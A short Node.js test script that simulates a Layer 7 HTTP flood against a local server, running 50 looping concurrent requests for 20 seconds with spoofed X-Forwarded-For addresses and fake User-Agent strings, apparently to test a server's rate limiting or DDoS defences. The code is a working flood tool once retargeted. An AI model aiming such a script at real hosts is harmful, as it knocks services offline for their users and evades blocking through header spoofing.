// Test/ddos-test.js - Simulates a Layer 7 Botnet Attack
const http = require('http');

const TARGET_URL = 'http://localhost:9000';
const DURATION = 20000; // Attack for 20 seconds
const CONCURRENT_BOTS = 50; // Simulate 50 "bots" attacking at the exact same time

// Fake User-Agents to look like different devices/browsers
const BOTS = [
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64)",
  "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7)",
  "Mozilla/5.0 (Linux; Android 10; SM-G960F)",
  "Googlebot/2.1 (+http://www.google.com/bot.html)",
  "curl/7.68.0"
];

console.log(`🤖 Starting DDoS Simulation (Layer 7 HTTP Flood)...`);
console.log(`Target: ${TARGET_URL} | Simulating ${CONCURRENT_BOTS} concurrent bots.`);

let totalRequests = 0;
let activeBots = 0;

function attack() {
  if (activeBots >= CONCURRENT_BOTS) return;
  activeBots++;

  // Pick a random fake identity
  const fakeIP = `192.168.${Math.floor(Math.random()*255)}.${Math.floor(Math.random()*255)}`;
  const fakeUA = BOTS[Math.floor(Math.random() * BOTS.length)];

  const req = http.get(TARGET_URL, {
    headers: {
      'X-Forwarded-For': fakeIP, // Spoofed IP
      'User-Agent': fakeUA       // Spoofed Browser
    }
  }, (res) => {
    res.on('data', () => {});
    res.on('end', () => {
      activeBots--;
      totalRequests++;
      attack(); // Bot immediately attacks again
    });
  }).on('error', (err) => {
    activeBots--;
    totalRequests++;
    attack(); // Bot retries even if it fails
  });
}

// Launch the botnet
for (let i = 0; i < CONCURRENT_BOTS; i++) {
  attack();
}

// Stop after duration
setTimeout(() => {
  console.log(`\n🏁 DDoS Simulation finished.`);
  console.log(`Total malicious requests sent: ${totalRequests}`);
  process.exit(0);
}, DURATION);